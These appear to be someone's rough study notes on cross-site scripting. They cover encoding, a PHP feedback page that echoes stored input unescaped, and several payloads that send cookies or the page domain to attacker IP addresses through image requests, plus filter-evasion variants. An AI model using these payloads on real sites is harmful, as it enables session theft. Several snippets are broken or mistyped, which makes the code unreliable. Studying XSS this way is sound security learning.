The most common special 
this console trick is so freaking goood


`< > ' " { } ;`
Secure and HttpOnly. Interesting 
Javascript can handle : Hex & Unicode
### Evals
`+ , - , & , | `
## Encoding 
URL Encoding(percent encoding) Used to convert  non ASCII characters in URLs  .`SPACE to %20`
HTML Encoding(Character references ) used to display characters (tag elements). `< to &it`
```javascript
alert
confirm
prompt
print
write
console.log

<script>
   var exfil = new Image();
   exfil.src = "http://10.0.143.1:8080/attack?data=" + encodeURIComponent(document.do main);
</script>
```
## The flaw
```php
//data being stored
<?php
include "database.php";
$sql = "INSERT INTO feedback(name, text) VALUES (?,?)";
$stmt = $conn->prepare($sql);
$stmt->bind_param("ss", $_POST['name'], $_POST['comment']);-----
$stmt->execute();
?>
//data when requested sanitized?
<?php
include "database.php";
$sql = "SELECT name, text FROM feedback";
$result = $conn->query($sql);
if ($result->num_rows > 0) {
while($row = $result->fetch_assoc()) {
echo "<tr><td> " . $row["name"]. "</td><td>" . $row["text"]. "</td></t
r>";
}
 else  "No results for $result ... :("; 
 ?>
```
### CSP Evaluator
from google
- find another endpoint to echo text then src=that endpoint
## Content Injection
((practice ))




```js
<script>a='coo';n='kie';new Image().src=`http://192.168.147.174:8080/log?data=${btoa(document.(a+b))}`;</script>

moz@moz-hub:~$ 


<script>new Image().src="http://10.0.143.1:8080/log?data=".concat(btoa(document.cookie));</script>
```

```javascript

<iframe src="http://10.11.0.4/report" height=”0” width=”0”></iframe>
<script>

   var exfil = new Image();
   exfil.src = "http://10.0.143.1:8080/attack?data=" + encodeURIComponent(document.domain);
</script>
//evasion
<script>alert(/ahmed/)</script>
<scr<script>ipt>alert(/ahmed/)</script>
<a href=javascript:confirm()> 
```
and open [[SSH services]] to port 80

## Reflected


## Stored

## DOM
Some frameworks 
